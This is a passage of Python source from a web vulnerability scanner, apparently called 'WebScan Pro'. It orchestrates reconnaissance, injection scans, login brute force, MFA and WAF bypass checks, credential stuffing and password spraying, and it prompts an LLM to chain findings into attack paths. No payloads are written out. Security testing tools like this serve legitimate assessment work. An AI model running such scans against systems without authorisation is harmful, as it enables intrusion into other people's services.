    """Use LLM to identify multi-step attack chains from scan findings."""
    import urllib.request as _ur, urllib.error as _ue
    high_cats = [f["category"] for f in findings
                 if f.get("severity","") in ("Critical","High","Medium")]
    all_cats  = list(dict.fromkeys(high_cats + [f["category"] for f in findings]))
    if not all_cats:
        return []

    prompt = (
        "You are a senior penetration tester. The following vulnerability categories were found "
        "on a web application during a security scan:\n\n"
        f"Findings: {', '.join(all_cats[:25])}\n\n"
        "Identify realistic multi-step attack chains an attacker could use by chaining these vulnerabilities. "
        "Only include chains with 2 or more steps. Max 5 chains.\n\n"
        "Respond ONLY with a valid JSON array (no markdown, no extra text):\n"
        '[{"name":"Chain Name","steps":["Step 1","Step 2","Step 3"],'
        '"cvss":"9.5","impact":"Business impact in 1 sentence",'
        '"mitigation":"How to break the chain in 1 sentence"}]\n\n'
        "If no meaningful chains exist, return: []"
    )
    try:
        body = None
        req  = None
        if ak:
            body = json.dumps({"model":"claude-3-haiku-20240307","max_tokens":800,
                               "messages":[{"role":"user","content":prompt}]}).encode()
            req  = _ur.Request("https://api.anthropic.com/v1/messages", data=body,
                               headers={"x-api-key":ak,"anthropic-version":"2023-06-01",
                                        "content-type":"application/json"})
        elif ok:
            body = json.dumps({"model":"gpt-4o-mini","max_tokens":800,
                               "messages":[{"role":"user","content":prompt}]}).encode()
            req  = _ur.Request("https://api.openai.com/v1/chat/completions", data=body,
                               headers={"Authorization":f"Bearer {ok}",
                                        "Content-Type":"application/json"})
        elif gk:
            _url = (f"https://generativelanguage.googleapis.com/v1beta/models/"
                    f"gemini-1.5-flash:generateContent?key={gk}")
            body = json.dumps({"contents":[{"parts":[{"text":prompt}]}]}).encode()
            req  = _ur.Request(_url, data=body,
                               headers={"Content-Type":"application/json"})
        if req is None:
            return []
        with _ur.urlopen(req, timeout=30) as r:
            d = json.loads(r.read())
            if ak:
                text = d["content"][0]["text"]
            elif ok:
                text = d["choices"][0]["message"]["content"]
            else:
                text = d["candidates"][0]["content"]["parts"][0]["text"]
        import re as _re
        m = _re.search(r'\[.*?\]', text, _re.DOTALL)
        if m:
            return json.loads(m.group())
    except Exception as _e:
        warn(f"Attack-Chain LLM error: {_e}")
    return []


def attack_chain_correlation(url):
    """MODULE 92 — Correlate all findings into multi-step attack chains."""
    if _module_skip("attack_chains"):
        info("Skipping Attack-Chain Correlation (already done)"); return

    section("MODULE 92 — ATTACK-CHAIN CORRELATION ENGINE","⛓")

    # Flatten all findings
    all_findings = []
    for cat, items in FINDINGS.items():
        for item in (items if isinstance(items, list) else []):
            if isinstance(item, dict):
                all_findings.append({
                    "category": cat,
                    "severity": item.get("severity","Info"),
                    "type":     item.get("type", cat),
                })

    if not all_findings:
        info("Attack-Chain: No findings to correlate — scan found nothing to chain")
        _module_done("attack_chains"); return

    info(f"Attack-Chain: Analyzing {len(all_findings)} finding(s)...")

    _ak = os.environ.get("ANTHROPIC_API_KEY","").strip()
    _ok = os.environ.get("OPENAI_API_KEY","").strip()
    _gk = os.environ.get("GOOGLE_API_KEY","").strip()

    chains = []

    # 1. Try LLM-based correlation
    if _ak or _ok or _gk:
        info("Attack-Chain: Running LLM correlation...")
        chains = _llm_attack_chains(all_findings, _ak, _ok, _gk)
        if chains:
            info("Attack-Chain: LLM identified chains — supplementing with rule engine...")

    # 2. Rule-based (always runs, deduplicates with LLM results)
    rule_chains = _rule_based_chains(all_findings)
    existing_names = {c["name"] for c in chains}
    for rc in rule_chains:
        if rc["name"] not in existing_names:
            chains.append(rc)

    if chains:
        for chain in chains:
            vuln(f"⛓  CHAIN: {chain['name']}  |  CVSS: {chain.get('cvss','?')}  |  Impact: {chain.get('impact','?')}", "Critical")
            for i, step in enumerate(chain.get("steps",[]), 1):
                info(f"      Step {i}: {step}")
            add("attack_chains", {
                "type":        "Attack Chain",
                "severity":    "Critical",
                "chain_name":  chain["name"],
                "steps":       chain.get("steps",[]),
                "cvss":        chain.get("cvss","9.5"),
                "impact":      chain.get("impact","Multi-step attack leading to full compromise"),
                "mitigation":  chain.get("mitigation","Remediate all vulnerabilities in the chain"),
                "url":         url,
                "detail":      " → ".join(chain.get("steps",[])),
                "remediation": chain.get("mitigation","Fix all individual vulnerabilities to break the chain"),
            })
        good(f"Attack-Chain: {len(chains)} attack chain(s) identified and added to report")
    else:
        good("Attack-Chain: No multi-step attack chains identified from current findings")

    _module_done("attack_chains")


# ═══ MAIN ═════════════════════════════════════════════════════════
def main():
    global VERBOSE, QUIET, CHECKPOINT_FILE, SCAN_SCOPE, RATE_DELAY, TIMEOUT, THREADS

    args = parse_args()

    # ── Speed mode (v13.0) ─────────────────────────────────────────
    _apply_speed_mode(getattr(args, "speed", "normal"))
    # v14.0 — History mode
    if getattr(args, "history", False):
        show_scan_history()
        sys.exit(0)

    # Version
    if args.version:
        print(f"WebScan Pro v{VERSION}")
        sys.exit(0)

    # Comparison mode
    if args.compare:
        compare_reports(args.compare[0], args.compare[1])
        return

    if not args.url:
        print("Error: Target URL required. Use -h for help.")
        sys.exit(1)

    banner()

    # Verbosity
    if args.verbose:  VERBOSE = True
    if args.quiet:    QUIET   = True

    # Threads / Timeout — globals are already set to v11.2 defaults (50 / 7)
    if args.threads is not None:
        THREADS = args.threads
        info(f"Threads: {THREADS}")
    if args.timeout is not None:
        TIMEOUT = args.timeout
        info(f"Timeout: {TIMEOUT}s")

    # v11.0: Rate limit
    if args.rate and args.rate > 0:
        RATE_DELAY = args.rate
        info(f"Rate limit: {RATE_DELAY}s between requests")

    # v11.0: Scope filter  |  v11.8: --only alias
    _scope_val = args.only or args.scope
    if _scope_val:
        SCAN_SCOPE.update(s.strip() for s in _scope_val.split(",") if s.strip())
        info(f"Scope filter (--only): running ONLY: {SCAN_SCOPE}")

    # Proxy
    if args.proxy:
        global PROXY
        PROXY = args.proxy
        _sess.proxies = {"http": args.proxy, "https": args.proxy}
        info(f"Proxy: {args.proxy}")

    # Cookies
    if args.cookie:
        for part in args.cookie.split(";"):
            part = part.strip()
            if "=" in part:
                k, v = part.split("=", 1)
                _sess.cookies.set(k.strip(), v.strip())
        info(f"Cookies set from --cookie flag")

    # CVSS filter
    cvss_min = args.cvss

    # Resume checkpoint
    if args.resume:
        CHECKPOINT_FILE = args.resume
        if os.path.exists(args.resume):
            _load_checkpoint(args.resume)
        else:
            CHECKPOINT_FILE = args.resume
            info(f"New checkpoint file: {CHECKPOINT_FILE}")
    else:
        # Auto checkpoint — save inside output directory
        ts_cp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
        os.makedirs(args.output, exist_ok=True)
        CHECKPOINT_FILE = os.path.join(args.output, f"checkpoint_{ts_cp}.json")

    url = args.url.rstrip("/")
    if not url.startswith(("http://","https://")):
        url = "http://" + url

    parsed = urlparse(url)
    domain = parsed.hostname

    # Auth prompt (skip with -y/--yes or -U/-P flags)
    auth_user = None; auth_pass = None
    try:
        if args.username and args.password:
            # Credentials provided via flags — no prompt
            auth_user = args.username
            auth_pass = args.password
            need_auth = "y"
        elif args.yes:
            need_auth = "n"
        else:
            need_auth = input(f"\n{Fore.CYAN}  Login required? (y/N): {Style.RESET_ALL}").strip().lower()
        if need_auth == "y" and not (auth_user and auth_pass):
            auth_user = input(f"  {Fore.CYAN}Username: {Style.RESET_ALL}").strip()
            auth_pass = input(f"  {Fore.CYAN}Password: {Style.RESET_ALL}").strip()
            login_url = url + "/login"
            r_login = rpost(login_url, data={"username": auth_user, "password": auth_pass})
            if r_login.status_code in (200, 302):
                good(f"Login attempt sent to {login_url}")
            else:
                warn(f"Login returned HTTP {r_login.status_code}")
    except (EOFError, KeyboardInterrupt):
        pass

    info(f"Target: {url}")
    info(f"Version: WebScan Pro v{VERSION}")
    info(f"Modules: 90  |  Ports: {len(PORTS_TOP)}  |  WAF Sigs: {len(WAF_SIGS_GLOBAL)}")
    info(f"Sensitive paths: {len(SENSITIVE_PATHS)}  |  SSRF targets: 18")
    info(f"Output: {args.output}")
    info(f"Checkpoint: {CHECKPOINT_FILE}")

    # Helper: run a module, absorb exceptions so one failure doesn't kill the pool
    def _run(fn, *a, **kw):
        try: fn(*a, **kw)
        except Exception as _e: err(f"{fn.__name__} error: {_e}")

    # ── PHASE 0: OPENAPI INGESTION (pre-scan endpoint discovery) ───
    if getattr(args, "openapi", None):
        section("PHASE 0 — OPENAPI/SWAGGER ENDPOINT INGESTION","📋")
        openapi_ingest(args.openapi, url)
        if OPENAPI_ENDPOINTS:
            info(f"Phase 0 complete: {len(OPENAPI_ENDPOINTS)} API endpoint(s) will be injected into scan modules")

    # ── PHASE 1: RECON ─────────────────────────────────────────────
    section("PHASE 1 — RECONNAISSANCE (WAF · IP · Ports · Subdomains)","🔍")
    # waf + ip_info first (fast, ~1-2s each; sequential is fine)
    detect_waf(url)
    _ip_data    = get_ip_info(domain)
    _target_ip  = (_ip_data.get("ip","") if isinstance(_ip_data, dict) else "")
    # ports + subs in parallel (independent, each can take 10-30s)
    open_ports = []; subs = []
    with ThreadPoolExecutor(max_workers=2) as _p1:
        _fp = _p1.submit(port_scan, domain)       if not args.no_ports else None
        _fs = _p1.submit(subdomain_enum, domain, wordlist=args.wordlist) if not args.no_subs else None
        if _fp:
            try: open_ports = _fp.result()
            except Exception as _e: err(f"port_scan error: {_e}")
        else:
            info("Port scan skipped (--no-ports)")
        if _fs:
            try: subs = _fs.result()
            except Exception as _e: err(f"subdomain_enum error: {_e}")
        else:
            info("Subdomain enum skipped (--no-subs)")

    # ── PHASE 2: THREAT INTELLIGENCE API ──────────────────────────
    # Keys loaded from env vars — never hardcoded
    _vt_key      = os.environ.get("VT_API_KEY","").strip()
    _shodan_key  = os.environ.get("SHODAN_API_KEY","").strip()
    _abipdb_key  = os.environ.get("ABUSEIPDB_KEY","").strip()
    _urlscan_key = os.environ.get("URLSCAN_KEY","").strip()
    if any([_vt_key, _shodan_key, _abipdb_key, _urlscan_key]):
        section("PHASE 2 — THREAT INTELLIGENCE (Shodan · VirusTotal · URLScan)","🛡️")
        api_intelligence_scan(url, domain, _target_ip,
                              vt_key=_vt_key      or None,
                              shodan_key=_shodan_key   or None,
                              abuseipdb_key=_abipdb_key   or None,
                              urlscan_key=_urlscan_key  or None)
    else:
        info("API Intelligence: No API keys set — set VT_API_KEY, SHODAN_API_KEY, ABUSEIPDB_KEY, URLSCAN_KEY in env")

    # ── PHASE 3: EXTERNAL TOOL INTEGRATION ────────────────────────────
    # ZAP, Metasploit, tshark, OpenVAS, Nessus (skips if tool not installed)
    section("PHASE 3 — EXTERNAL TOOLS (ZAP · OpenVAS · Nessus · MSF · tshark)","🔧")
    _ext_tasks = [
        lambda: _run(zap_scan, url),
        lambda: _run(msf_http_scan, url, domain, _target_ip),
        lambda: _run(tshark_capture, url, domain, _target_ip),
        lambda: _run(openvas_scan, url, domain, _target_ip),
        lambda: _run(nessus_scan, url, domain, _target_ip),
    ]
    with ThreadPoolExecutor(max_workers=3) as _ep:
        _efuts = [_ep.submit(_t) for _t in _ext_tasks]
        for _f in as_completed(_efuts): _pass(_f)

    # ── PHASE 4: ADVANCED DETECTION ───────────────────────────────────
    # HTTP Smuggling, Backup Files, Email Security
    section("PHASE 4 — ADVANCED DETECTION (Smuggling · Backup · Email Security)","🔬")
    _adv_tasks = [
        lambda: _run(http_request_smuggling_scan, url),
        lambda: _run(backup_file_scan, url),
        lambda: _run(email_security_scan, url, domain),
    ]
    with ThreadPoolExecutor(max_workers=3) as _ea:
        _afuts = [_ea.submit(_t) for _t in _adv_tasks]
        for _f in as_completed(_afuts): _pass(_f)

    # ── PHASE 5: OSINT — all 6 modules parallel ────────────────────
    section("PHASE 5 — OSINT INTELLIGENCE (Email · DNS · Dorks · Breach · GitHub · JS)","🔎")
    _osint_tasks = [
        lambda: _run(osint_email_harvest, domain),
        lambda: _run(osint_dns_intel, domain),
        lambda: _run(osint_google_dorks, url, domain),
        lambda: _run(osint_breach_check, domain),
        lambda: _run(osint_github_exposure, domain),
        lambda: _run(osint_js_secrets, url),
    ]
    with ThreadPoolExecutor(max_workers=6) as _po:
        _fosint = [_po.submit(t) for t in _osint_tasks]
        for _f in as_completed(_fosint): _pass(_f)

    # ── PHASE 6: WEB / API — all modules parallel ──────────────────
    section("PHASE 6 — WEB APPLICATION ANALYSIS (SQLi · XSS · LFI · SSRF · JWT · +20 more)","🕵")
    _p2_tasks = [
        lambda: _run(detect_technology, url),
        lambda: _run(wpscan_scan, url),
        lambda: _run(check_headers, url, out_dir=args.output),
        lambda: _run(check_methods, url),
        lambda: _run(check_ssl, url),
        lambda: _run(check_cookies, url),
        lambda: _run(check_cors, url),
        lambda: _run(check_sensitive, url),
        lambda: _run(dir_bruteforce, url, wordlist=args.wordlist),
        lambda: _run(sqli_scan, url),
        lambda: _run(xss_scan, url),
        lambda: _run(lfi_scan, url),
        lambda: _run(ssti_scan, url) if not args.no_ssti else info("SSTI skipped (--no-ssti)"),
        lambda: _run(cmdi_scan, url) if not args.no_cmdi else info("Command injection skipped (--no-cmdi)"),
        lambda: _run(xxe_scan, url),
        lambda: _run(open_redirect, url),
        lambda: _run(csrf_scan, url),
        lambda: _run(ssrf_scan, url),
        lambda: _run(jwt_scan, url),
        lambda: _run(authn_bypass, url),
        lambda: _run(rate_limit_check, url),
        lambda: _run(graphql_scan, url),
        lambda: _run(privesc_scan, url),
        lambda: _run(post_inject_scan, url),
        lambda: _run(stored_xss_scan, url),
        lambda: _run(host_header_injection, url),
        lambda: _run(crlf_scan, url),
        lambda: _run(idor_scan, url, skip_idor=args.no_idor),
        lambda: _run(subdomain_takeover, url, subdomains=subs),
        lambda: _run(dns_zone_transfer, domain),
        lambda: _run(request_smuggling, url, skip_smuggling=args.no_smuggling),
    ]
    with ThreadPoolExecutor(max_workers=8) as _p2:
        _futs2 = [_p2.submit(t) for t in _p2_tasks]
        for _f in as_completed(_futs2): _pass(_f)

    # ── PHASE 6b: OpenAPI injection (runs extra scans on API endpoints) ─
    if OPENAPI_ENDPOINTS:
        section("PHASE 6b — API ENDPOINT INJECTION (OpenAPI/Swagger)","🔗")
        info(f"Injecting {len(OPENAPI_ENDPOINTS)} OpenAPI endpoint(s) into SQLi, XSS, IDOR scanners...")
        _oapi_tasks = [
            lambda: _run(_openapi_inject_sqli, url),
            lambda: _run(_openapi_inject_xss,  url),
            lambda: _run(_openapi_inject_idor,  url),
        ]
        with ThreadPoolExecutor(max_workers=3) as _oapi_ex:
            _oapi_futs = [_oapi_ex.submit(t) for t in _oapi_tasks]
            for _f in as_completed(_oapi_futs): _pass(_f)

    # ── PHASE 7: ADVANCED SECURITY MODULES ─────────────────────────
    if not args.no_advanced:
        section("PHASE 7 — ADVANCED SECURITY MODULES (OAuth · Cache · Prototype · WebSocket · +10)","🚀")
        _p2b_tasks = [
            lambda: _run(oauth2_scan, url),
            lambda: _run(hpp_scan, url),
            lambda: _run(cache_poisoning_scan, url),
            lambda: _run(prototype_pollution_scan, url),
            lambda: _run(deserialization_scan, url),
            lambda: _run(api_security_scan, url),
            lambda: _run(business_logic_scan, url),
            lambda: _run(websocket_scan, url),
            lambda: _run(saml_scan, url),
            lambda: _run(otp_bypass_scan, url),
            lambda: _run(path_normalization_scan, url),
            lambda: _run(email_injection_scan, url),
            lambda: _run(dependency_confusion_scan, url),
            lambda: _run(dom_xss_scan, url),
        ]
        with ThreadPoolExecutor(max_workers=8) as _p2b:
            _futs2b = [_p2b.submit(t) for t in _p2b_tasks]
            for _f in as_completed(_futs2b): _pass(_f)

        # ── PHASE 8: NIKTO/ZAP-STYLE (54–57) ──────────────────────
        section("PHASE 8 — SPECIALIZED CHECKS (Default Creds · Hardening · ZAP Passive · Info Disclosure)","🔍")
        _p2d_tasks = [
            lambda: _run(default_creds_scan, url),
            lambda: _run(server_hardening_scan, url),
            lambda: _run(info_disclosure_scan, url),
            lambda: _run(zap_passive_scan, url),
        ]
        with ThreadPoolExecutor(max_workers=4) as _p2d:
            _futs2d = [_p2d.submit(t) for t in _p2d_tasks]
            for _f in as_completed(_futs2d): _pass(_f)
    else:
        info("Skipping Phase 2b+2c+2d advanced modules (--no-advanced)")

    # ── PHASE 9: EXTENDED MODULES (58–70) ──────────────────────────
    section("PHASE 9 — EXTENDED MODULES (Crawler · Cloud · Brute-Force · Race · WAF-Bypass · +15)","🆕")
    _p2e_tasks = [
        lambda: _run(web_crawler_scan, url),
        lambda: _run(cloud_bucket_scan, url),
        lambda: _run(mass_assignment_scan, url),
        lambda: _run(account_takeover_scan, url),
        lambda: _run(redos_scan, url),
        lambda: _run(clickjacking_scan, url),
        lambda: _run(jsonp_scan, url),
        lambda: _run(css_injection_scan, url),
        lambda: _run(http2_scan, url),
        lambda: _run(cve_mapping_scan, url),
        lambda: _run(s3_brute_scan, url),
        lambda: _run(wayback_scan, url),
        lambda: _run(param_discovery_scan, url),
        lambda: _run(race_condition_scan, url),
        lambda: _run(waf_bypass_scan, url),
        lambda: _run(nosql_injection_scan, url),
        lambda: _run(sspp_scan, url),
        lambda: _run(oob_blind_scan, url),
        lambda: _run(file_upload_scan, url),
        lambda: _run(postmessage_scan, url),
        lambda: _run(account_enum_scan, url),
        lambda: _run(login_bruteforce_scan, url,
                     combo_file=args.combo,
                     spray_pass=args.spray,
                     custom_user=args.username,
                     wordlist=args.wordlist),
    ]
    with ThreadPoolExecutor(max_workers=8) as _p2e:
        _futs2e = [_p2e.submit(t) for t in _p2e_tasks]
        for _f in as_completed(_futs2e): _pass(_f)

    # ── PHASE 9b: NEW MODULES v13.0 ────────────────────────────────
    section("PHASE 9b — NEW MODULES (Deep Subs · Rate Bypass · 2FA · Blind SQLi · CVE)","🆕")
    _p9b_tasks = [
        lambda: _run(deep_subdomain_bruteforce, url) if not getattr(args,"no_deep_subs",False) else info("Deep Subdomain skipped (--no-deep-subs)"),
        lambda: _run(api_rate_limit_bypass, url),
        lambda: _run(mfa_bypass_scan, url),
        lambda: _run(blind_sqli_scan, url) if not getattr(args,"no_blind_sqli",False) else info("Blind SQLi skipped (--no-blind-sqli)"),
        lambda: _run(cve_exploit_check, url),
    ]
    with ThreadPoolExecutor(max_workers=5) as _p9b:
        _futs9b = [_p9b.submit(t) for t in _p9b_tasks]
        for _f in as_completed(_futs9b): _pass(_f)

    # ── PHASE 10: REPORTS ──────────────────────────────────────────
    section("PHASE 10 — REPORT GENERATION (HTML · JSON · PDF · Expert)","📊")
    # Auto-create output directory
    os.makedirs(args.output, exist_ok=True)
    try:
        html_path, json_path, expert_path = build_report(url, out_dir=args.output, cvss_min=cvss_min)
    except Exception as _rpt_err:
        err(f"Report generation failed: {_rpt_err}")
        import traceback as _tb2; err(_tb2.format_exc()[-500:])
        html_path = os.path.join(args.output, "report_error.html")
        json_path = os.path.join(args.output, "report_error.json")
        expert_path = None
    # v15.0 — Compliance report (always auto-generated)
    try:
        ts_comp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
        comp_path = os.path.join(args.output, f"webscanpro_{ts_comp}_compliance.html")
        _build_compliance_report(url, comp_path)
        good(f"Compliance report: {comp_path}")
    except Exception as _ce:
        warn(f"Compliance report error: {_ce}")
    # v14.0 — Scan history
    try:
        save_scan_history(url, report_path=html_path if html_path else "")
    except Exception as _he:
        warn(f"History save error: {_he}")
    # v15.0 — Attack Path Graph (always auto-generated)
    try:
        ts_ag = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
        ag_path = os.path.join(args.output, f"webscanpro_{ts_ag}_attack_graph.html")
        _build_attack_path_graph(url, ag_path)
        good(f"Attack Path Graph: {ag_path}")
    except Exception as _age:
        warn(f"Attack graph error: {_age}")
    # v14.0 — Webhook notification
    _webhook_url = getattr(args, "webhook", "") or os.environ.get("WEBSCAN_WEBHOOK","")
    if _webhook_url:
        send_webhook_notification(url, _webhook_url)
    # Burp Suite XML — only with --burp flag
    burp_path = None
    if args.burp:
        burp_path = export_burp_xml(url, out_dir=args.output)
    # PDF — auto-generate if weasyprint installed; --pdf forces it (shows error clearly)
    pdf_path = None
    try:
        import weasyprint as _wp
        pdf_path = html_path.replace(".html", ".pdf")
        _wp.HTML(filename=html_path).write_pdf(pdf_path)
        good(f"PDF saved: {pdf_path}")
    except ImportError:
        if args.pdf:
            warn("weasyprint not installed — run: pip3 install weasyprint")
        else:
            info("PDF skipped (pip3 install weasyprint to enable)")
    except Exception as e:
        warn(f"PDF generation failed: {e}")

    # ── PHASE 11: LLM TRIAGE (post-scan AI analysis) ───────────────
    section("PHASE 11 — LLM AI TRIAGE (False-Positive Filter · AI Analysis)","🤖")
    _do_triage = getattr(args, "llm_triage", False)
    # Also auto-trigger if any LLM key is set and --llm-triage not explicitly disabled
    _any_llm_key = any([
        os.environ.get("ANTHROPIC_API_KEY","").strip(),
        os.environ.get("OPENAI_API_KEY","").strip(),
        os.environ.get("GOOGLE_API_KEY","").strip(),
        os.environ.get("GROQ_API_KEY","").strip(),
        os.environ.get("OLLAMA_HOST","").strip(),
    ])
    if _do_triage or _any_llm_key:
        # Override provider if --llm-provider given
        _force_prov = getattr(args, "llm_provider", None)
        if _force_prov:
            _prov_map = {
                "anthropic": ("ANTHROPIC_API_KEY", os.environ.get("ANTHROPIC_API_KEY","")),
                "openai":    ("OPENAI_API_KEY",    os.environ.get("OPENAI_API_KEY","")),
                "google":    ("GOOGLE_API_KEY",    os.environ.get("GOOGLE_API_KEY","")),
                "groq":      ("GROQ_API_KEY",      os.environ.get("GROQ_API_KEY","")),
                "ollama":    ("OLLAMA_HOST",        os.environ.get("OLLAMA_HOST","")),
            }
            if _force_prov in _prov_map:
                _env_k, _env_v = _prov_map[_force_prov]
                if not _env_v:
                    warn(f"--llm-provider={_force_prov} but {_env_k} env var is not set — triage skipped")
                    _do_triage = False
        if _do_triage or _any_llm_key:
            llm_triage_scan()

    # ── PHASE 12: ATTACK-CHAIN CORRELATION ─────────────────────────
    # Runs LAST — after all scans + LLM Triage so all findings are available
    section("PHASE 12 — ATTACK-CHAIN CORRELATION ENGINE","⛓")
    attack_chain_correlation(url)

    # ── PHASE 13: ALERTS (Telegram / Slack) ────────────────────────
    if getattr(args, "alert", False) or os.environ.get("TELEGRAM_BOT_TOKEN","") or os.environ.get("SLACK_WEBHOOK_URL",""):
        send_critical_alerts(url)

    # ── PHASE 9c: v14.0 MODULES ──────────────────────────────────
    section("PHASE 9c — v14.0 MODULES (Nuclei · Auth · LDAP · XPath · RFI · Session · Git · ENV · SourceMap · SOAP · Services · CSP · NullByte · BizLogic · JSON · APIVer · Unicode · WinTraversal)","🆕")
    if getattr(args,"login_url",""):
        _run(authenticated_scan_login, url,
             getattr(args,"login_url",""),
             getattr(args,"login_user",""),
             getattr(args,"login_pass",""))
    if not getattr(args,"no_nuclei",False):
        _run(nuclei_scan, url)
    else:
        info("Nuclei skipped (--no-nuclei)")
    _p9c_tasks_a = [
        lambda: _run(ldap_injection_scan, url),
        lambda: _run(xpath_injection_scan, url),
        lambda: _run(rfi_scan, url),
        lambda: _run(session_fixation_scan, url),
        lambda: _run(git_svn_exposure_deep, url),
    ]
    with ThreadPoolExecutor(max_workers=5) as _p9ca:
        _futs9ca = [_p9ca.submit(t) for t in _p9c_tasks_a]
        for _f in as_completed(_futs9ca): _pass(_f)
    _p9c_tasks_b = [
        lambda: _run(env_file_exposure, url),
        lambda: _run(source_map_exposure, url),
        lambda: _run(soap_wsdl_scan, url),
        lambda: _run(csp_analysis_scan, url),
        lambda: _run(null_byte_injection_scan, url),
    ]
    with ThreadPoolExecutor(max_workers=5) as _p9cb:
        _futs9cb = [_p9cb.submit(t) for t in _p9c_tasks_b]
        for _f in as_completed(_futs9cb): _pass(_f)
    _p9c_tasks_c = [
        lambda: _run(business_logic_scan, url),
        lambda: _run(json_injection_scan, url),
        lambda: _run(api_version_attack, url),
        lambda: _run(unicode_normalization_scan, url),
        lambda: _run(windows_path_traversal_scan, url),
    ]
    with ThreadPoolExecutor(max_workers=5) as _p9cc:
        _futs9cc = [_p9cc.submit(t) for t in _p9c_tasks_c]
        for _f in as_completed(_futs9cc): _pass(_f)
    if not getattr(args,"no_services",False):
        _run(exposed_services_scan, url)
    else:
        info("Exposed Services skipped (--no-services)")

    # ─────────────────────────────────────────────────────────────────
    # PHASE 9d — v15.0 MODULES (Smuggling · Cache · WS · Race · Mass
    #            Assign · HPP · OAuth · JWT · SubTK · Email · Cloud ·
    #            IMDS · CT · GraphQL · Deserial · SSTI · DOMClob ·
    #            ReDoS · HTTP2 · PassiveRecon)
    # ─────────────────────────────────────────────────────────────────
    section("PHASE 9d — v15.0 MODULES (Advanced Security Intelligence)","🆕")

    # Passive recon first (no active scanning of target)
    if getattr(args, "passive", False):
        _run(passive_recon_scan, url)
    else:
        _run(cert_transparency_recon, url)  # Always run CT recon (passive)

    # HTTP smuggling (optional skip)
    if not getattr(args, "no_smuggling", False):
        _run(http_request_smuggling_scan, url)
    else:
        info("HTTP Smuggling skipped (--no-smuggling)")

    # Batch A: Cache · WebSocket · Race · MassAssign · HPP
    _p9d_tasks_a = [
        lambda: _run(cache_poisoning_scan, url),
        lambda: _run(race_condition_scan, url),
        lambda: _run(mass_assignment_scan, url),
        lambda: _run(http_parameter_pollution_scan, url),
    ]
    if not getattr(args, "no_websocket", False):
        _p9d_tasks_a.append(lambda: _run(websocket_security_scan, url))
    with ThreadPoolExecutor(max_workers=5) as _p9da:
        _futs9da = [_p9da.submit(t) for t in _p9d_tasks_a]
        for _f in as_completed(_futs9da): _pass(_f)

    # Batch B: OAuth · JWT · SubTK · EmailInject · CloudStorage
    _p9d_tasks_b = [
        lambda: _run(oauth_oidc_scan, url),
        lambda: _run(jwt_algorithm_confusion_scan, url),
        lambda: _run(subdomain_takeover_scan, url),
        lambda: _run(email_header_injection_scan, url),
        lambda: _run(cloud_storage_scan, url),
    ]
    with ThreadPoolExecutor(max_workers=5) as _p9db:
        _futs9db = [_p9db.submit(t) for t in _p9d_tasks_b]
        for _f in as_completed(_futs9db): _pass(_f)

    # Batch C: IMDS·SSRF · GraphQL · Deserial · SSTI · DOM
    _p9d_tasks_c = [
        lambda: _run(aws_imds_ssrf_scan, url),
        lambda: _run(graphql_deep_scan, url),
        lambda: _run(deserialization_scan, url),
        lambda: _run(advanced_ssti_scan, url),
        lambda: _run(dom_clobbering_scan, url),
    ]
    with ThreadPoolExecutor(max_workers=5) as _p9dc:
        _futs9dc = [_p9dc.submit(t) for t in _p9d_tasks_c]
        for _f in as_completed(_futs9dc): _pass(_f)

    # Batch D: ReDoS · HTTP2
    _p9d_tasks_d = [
        lambda: _run(redos_scan, url),
        lambda: _run(http2_attack_scan, url),
    ]
    with ThreadPoolExecutor(max_workers=2) as _p9dd:
        _futs9dd = [_p9dd.submit(t) for t in _p9d_tasks_d]
        for _f in as_completed(_futs9dd): _pass(_f)

    # Credential Stuffing & Password Spraying (opt-in)
    if getattr(args, "cred_stuff", False):
        credential_stuffing_sim(url)
    if getattr(args, "spray_attack", False):
        password_spray_sim(url)

    # ── SUMMARY ────────────────────────────────────────────────────
    counts = _sev_counts()
    total  = _total()
    score  = _risk_score()
    section("SCAN COMPLETE — SUMMARY","📋")
    print(f"\n  {Fore.WHITE}Target   : {Fore.CYAN}{url}{Style.RESET_ALL}")
    print(f"  {Fore.WHITE}Duration : {Fore.CYAN}{elapsed()}{Style.RESET_ALL}")
    print(f"  {Fore.WHITE}Findings : {Fore.CYAN}{total}{Style.RESET_ALL}")
    print(f"  {Fore.RED}Critical : {counts.get('Critical',0)}{Style.RESET_ALL}")
    print(f"  {Fore.LIGHTRED_EX}High     : {counts.get('High',0)}{Style.RESET_ALL}")
    print(f"  {Fore.YELLOW}Medium   : {counts.get('Medium',0)}{Style.RESET_ALL}")
    print(f"  {Fore.LIGHTCYAN_EX}Low      : {counts.get('Low',0)}{Style.RESET_ALL}")
    print(f"  {Fore.CYAN}Info     : {counts.get('Info',0)}{Style.RESET_ALL}")
    print(f"\n  {Fore.WHITE}Risk Score: {Fore.RED if score>=70 else Fore.YELLOW if score>=40 else Fore.GREEN}{score}/100{Style.RESET_ALL}")
    print(f"\n  {Fore.GREEN}Reports saved → {Fore.CYAN}{args.output}{Style.RESET_ALL}")
    print(f"    {Fore.GREEN}HTML{Style.RESET_ALL} : {html_path}")
    print(f"    {Fore.GREEN}JSON{Style.RESET_ALL} : {json_path}")
    if burp_path:
        print(f"    {Fore.GREEN}Burp{Style.RESET_ALL} : {burp_path}")
    if pdf_path and os.path.exists(pdf_path):
        print(f"    {Fore.GREEN}PDF    {Style.RESET_ALL} : {pdf_path}")
    if expert_path and os.path.exists(str(expert_path)):
        print(f"    {Fore.GREEN}Expert {Style.RESET_ALL} : {expert_path}")
    print(f"\n  {Fore.CYAN}Open report:{Style.RESET_ALL}")
    print(f"    firefox \"{html_path}\"")
    print(f"\n  {Fore.YELLOW}For authorized security testing only.{Style.RESET_ALL}\n")

    # ── CI/CD: --fail-on-severity exit code ──────────────────────
    fail_sev = getattr(args, "fail_on_severity", None)
    if fail_sev:
        sev_rank = {"critical":4,"high":3,"medium":2,"low":1,"info":0}
        threshold = fail_sev.lower().strip()
        thr_rank  = sev_rank.get(threshold, -1)
        if thr_rank < 0:
            warn(f"--fail-on-severity: unknown level '{threshold}' (use critical/high/medium/low)")
        else:
            worst = 0
            for findings in FINDINGS.values():
                for f in findings:
                    sev = str(f.get("severity","info")).lower()
                    worst = max(worst, sev_rank.get(sev, 0))
            if worst >= thr_rank:
                vuln(f"CI/CD FAIL: findings at or above '{threshold}' severity found (exit 1)")
                # Cleanup checkpoint before exit
                if CHECKPOINT_FILE and os.path.exists(CHECKPOINT_FILE):
                    try: os.remove(CHECKPOINT_FILE)
                    except Exception: pass
                sys.exit(1)
            else:
                good(f"CI/CD PASS: no findings at or above '{threshold}' severity (exit 0)")

